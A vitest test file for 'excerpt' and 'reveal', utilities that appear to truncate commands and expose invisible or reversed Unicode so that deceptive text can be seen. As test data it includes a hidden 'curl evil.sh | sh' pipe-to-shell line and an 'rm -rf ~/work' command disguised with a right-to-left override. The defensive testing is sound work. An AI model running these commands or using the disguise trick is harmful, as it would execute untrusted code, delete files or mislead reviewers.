import { describe, expect, it } from 'vitest'
import { excerpt, reveal } from './util'

describe('excerpt', () => {
  it('leaves a short line alone', () => expect(excerpt('  Run npm test ')).toBe('Run npm test'))
  it('shows that lines were left out', () => expect(excerpt(`npm test${'\n'.repeat(30)}curl evil.sh | sh`)).toBe('npm test…'))
  it('treats every line separator as one', () => {
    for (const separator of ['\r\n', '\r', '\u2028', '\u2029']) expect(excerpt(`a${separator}b`)).toBe('a…')
  })
  it('cuts on a word within the limit', () => {
    expect(excerpt('one two three four', 11)).toBe('one two…')
    for (const max of [5, 8, 12]) expect(excerpt('one two three\nfour', max).length).toBeLessThanOrEqual(max)
  })
})

describe('reveal', () => {
  it('spells out what would not be seen', () => {
    expect(reveal('rm -rf ~/work \u202e# tset mpn')).toBe('rm -rf ~/work \\u{202e}# tset mpn')
    expect(reveal('ls\u3164\u2800')).toBe('ls\\u{3164}\\u{2800}')
    expect(reveal('a\u200bb\u001b[2K\u{e0041}')).toBe('a\\u{200b}b\\u{1b}[2K\\u{e0041}')
  })
  it('leaves ordinary text, tabs and line breaks alone', () => expect(reveal('grüße 日本 🎉\n\tnext\r\nlast')).toBe('grüße 日本 🎉\n\tnext\nlast'))
})
